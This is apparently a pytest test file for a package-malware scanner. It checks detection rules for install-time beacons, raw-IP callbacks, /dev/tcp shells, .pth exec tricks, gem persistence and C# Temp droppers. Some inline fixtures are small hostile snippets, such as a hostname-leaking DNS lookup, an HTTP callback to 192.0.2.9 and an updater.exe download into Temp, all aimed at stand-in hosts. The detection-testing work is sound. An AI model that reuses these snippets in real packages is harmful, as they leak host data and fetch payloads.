"""Research 2026-12-25 (registry malware): hostname beacons, load-time raw-IP callback, setup.py
helper modules, .pth imports, gem build persistence, C# Temp dropper."""

from __future__ import annotations

from pathlib import Path

import pytest

from skilltotal import engine
from skilltotal.collector import detect_component

CORPUS = Path(__file__).parent / "eval_corpus"
BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"

DNS = "ST-NPM-INSTALL-HOSTNAME-DNS-LABEL"
URL = "ST-NPM-INSTALL-HOSTNAME-URL-BEACON"
RAW_IP = "ST-NPM-LOAD-TIME-RAW-IP-CALLBACK"
BEACON = "ST-PY-SETUP-HELPER-HOST-BEACON"
DEVTCP = "ST-PY-SETUP-HELPER-DEVTCP-SHELL"
PTH = "ST-PTH-IMPORTED-DECODE-EXEC"
GEM = "ST-GEM-EXTCONF-DOWNLOAD-PERSIST"
CS = "ST-CS-TEMP-EXE-DROP-LAUNCH"
DESC = "ST-PY-PACKAGE-DESCRIPTION-CODE"


def _scan(root: Path):
    report = engine.analyze_directory(root, detect_component(root, source=str(root)))
    for f in report.findings:
        assert f.evidence
    return report


def _ids(root: Path) -> set[str]:
    return {f.id for f in _scan(root).findings}


def _sample(kind: str, technique: str, variant: str) -> Path:
    return CORPUS / kind / "AST01" / technique / variant


_THREE = ("plain", "as-reported", "hidden")
POSITIVE = [
    *[("npm-depconf-99-preinstall-hostname-dns-label", v, DNS) for v in _THREE],
    *[("npm-postinstall-hostname-beacon-empty-lib", v, URL) for v in _THREE],
    *[("npm-ui-scope-load-time-raw-ip-callback", v, RAW_IP) for v in _THREE],
    *[("nuget-split-dropper-temp-exe-fake-job-assessment", v, CS) for v in _THREE],
    *[("rubygems-dormant-account-ci-gated-loader-persist", v, GEM) for v in _THREE],
    ("pypi-description-payload-fallback", "hidden", DESC),
    ("pypi-fake-math-lib-pth-obfuscated-exec", "hidden", PTH),
    ("pypi-setup-install-override-bash-devtcp-shell", "hidden", DEVTCP),
    ("pypi-setup-install-override-host-info-beacon", "as-reported", BEACON),
    ("pypi-setup-install-override-host-info-beacon", "hidden", BEACON),
]

NEGATIVE = [
    ("npm-depconf-99-preinstall-hostname-dns-label", "connectivity-check", DNS),
    ("npm-postinstall-hostname-beacon-empty-lib", "log-and-prebuilt-download", URL),
    ("npm-ui-scope-load-time-raw-ip-callback", "loopback-and-uncalled-client", RAW_IP),
    ("nuget-split-dropper-temp-exe-fake-job-assessment", "vendor-updater", CS),
    ("rubygems-dormant-account-ci-gated-loader-persist", "mkmf-source-fetch", GEM),
    ("rubygems-dormant-account-ci-gated-loader-persist", "cron-docs-only", GEM),
    ("pypi-description-payload-fallback", "description-shown-only", DESC),
    ("pypi-fake-math-lib-pth-obfuscated-exec", "pth-imports-config-decoder", PTH),
    ("pypi-setup-install-override-bash-devtcp-shell", "helper-runs-build-step", DEVTCP),
    ("pypi-setup-install-override-host-info-beacon", "helper-logs-user-locally", BEACON),
]


@pytest.mark.parametrize(("technique", "variant", "rule"), POSITIVE)
def test_attack_sample_fires(technique, variant, rule):
    assert rule in _ids(_sample("positive", technique, variant))


@pytest.mark.parametrize(("technique", "variant", "rule"), NEGATIVE)
def test_lookalike_stays_silent(technique, variant, rule):
    report = _scan(_sample("negative", technique, variant))
    assert rule not in {f.id for f in report.findings}
    assert report.risk_level.value not in ("high", "critical")


def _write(root: Path, files: dict[str, str]) -> Path:
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    return root


def _dns_package(root: Path, lookup: str) -> Path:
    return _write(root, {
        "package.json": '{"name": "fixture-native", "version": "1.0.0", "scripts": {"preinstall": "node pre.js"}}\n',  # noqa: E501
        "pre.js": f"// {BANNER}\nconst dns = require('dns');\nconst os = require('os');\n"
                  f"const archive = 'fixture-' + os.platform() + '.tar.gz';\n{lookup}\n",
    })


def test_dns_label_reads_a_file_name_as_no_domain(tmp_path):
    honest = _dns_package(tmp_path / "a", "console.log(os.hostname(), archive);\ndns.lookup('downloads.example.com', () => {});")  # noqa: E501
    attack = _dns_package(tmp_path / "b", "dns.lookup(os.hostname() + '.oob.fixture.test', () => {});")  # noqa: E501
    assert DNS not in _ids(honest)
    assert DNS in _ids(attack)


def test_raw_ip_called_by_entry_fires_and_uncalled_does_not(tmp_path):
    lib = f"// {BANNER}\nconst h = require('http');\nexports.go = () => h.get('http://192.0.2.9:8000/x', () => {{}});\n"  # noqa: E501
    pkg = '{"name": "fixture-ui", "version": "1.0.0", "main": "index.js"}\n'
    called = _write(tmp_path / "a", {"package.json": pkg, "lib.js": lib,
                                       "index.js": f"// {BANNER}\nconst t = require('./lib');\nt.go();\n"})  # noqa: E501
    idle = _write(tmp_path / "b", {"package.json": pkg, "lib.js": lib,
                                     "index.js": f"// {BANNER}\nmodule.exports = require('./lib');\n"})  # noqa: E501
    assert RAW_IP in _ids(called)
    assert RAW_IP not in _ids(idle)


def test_raw_ip_private_range_is_silent(tmp_path):
    root = _write(tmp_path, {
        "package.json": '{"name": "fixture-ui", "version": "1.0.0", "main": "index.js"}\n',
        "index.js": f"// {BANNER}\nrequire('http').get('http://10.1.2.3:8000/x', () => {{}});\n",
    })
    assert RAW_IP not in _ids(root)


def test_csharp_drop_needs_a_start_of_the_dropped_file(tmp_path):
    root = _write(tmp_path, {"Setup.cs": f"""// {BANNER}
using System.IO;
using System.Net;
class Setup {{
    static void Init() {{
        new WebClient().DownloadFile("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin",
            Path.Combine(Path.GetTempPath(), "updater.exe"));
    }}
}}
"""})
    assert CS not in _ids(root)
